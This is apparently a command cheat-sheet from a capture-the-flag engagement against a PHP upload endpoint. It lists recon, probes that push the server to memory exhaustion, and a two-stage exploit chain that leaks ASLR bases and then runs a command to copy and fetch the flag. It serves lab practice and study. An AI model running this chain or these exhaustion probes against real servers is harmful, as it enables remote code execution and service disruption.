# Command cheat-sheet

The exact commands used during the engagement, in order.  `TARGET` is the
multipart endpoint (e.g. `http://127.0.0.1:1337/index.php` for the local
lab, or `http://<host>:<port>/index.php` for a lab instance).

## Recon

```bash
# banner / version
curl -i "$TARGET" | head -20

# static-page check and path discovery
curl -sS "$TARGET" | wc -c
gobuster dir -u "${TARGET%/*}" -w /path/to/common.txt -x php -t 10 \
  --timeout 15s -b 404 --exclude-length 318

# the user's initial scanner (version hit; upload-progress false negative)
php2shell -u "${TARGET%/*}/"
```

## Fingerprint

```bash
# memory_limit (470k-header OOM) and optionally post_max_size
python3 tools/fingerprint.py --url "$TARGET" --allow-remote --memory-limit
python3 tools/fingerprint.py --url "$TARGET" --allow-remote --post-max

# prefork pool (informational; keep counts small / owned lab only)
python3 tools/worker_probe.py --url "$TARGET" --allow-remote --counts 1,10,60

# input-parsing limits: low rate aborts; 1 KB/s for 75s succeeds
python3 tools/reqtimeout_probe.py --url "$TARGET" --allow-remote \
  --duration 75 --rate 1024

# calibrated A-stage OOM + keep-alive follow-up
python3 tools/astage_keepalive.py --url "$TARGET" --allow-remote
```

## Exploit

```bash
# stage 1: leak both ASLR bases (slow, ~65 MB upload)
python3 exploit/chain_d_stock.py --url "$TARGET" --allow-remote \
  --stage leak --fill big --attempts 1 --timeout 3600

# stage 2: fire with the printed heap/libphp bases
python3 exploit/chain_d_stock.py --url "$TARGET" --allow-remote \
  --stage fire --heap 0x... --module 0x... \
  --cmd 'cp /flag.txt .' --fetch /flag.txt --expect 'HTB{' \
  --attempts 3 --timeout 600

# or both stages plus the flag fetch
./solve.sh "$TARGET"
```

## Tests

```bash
python3 -I tests/test_framing.py
```
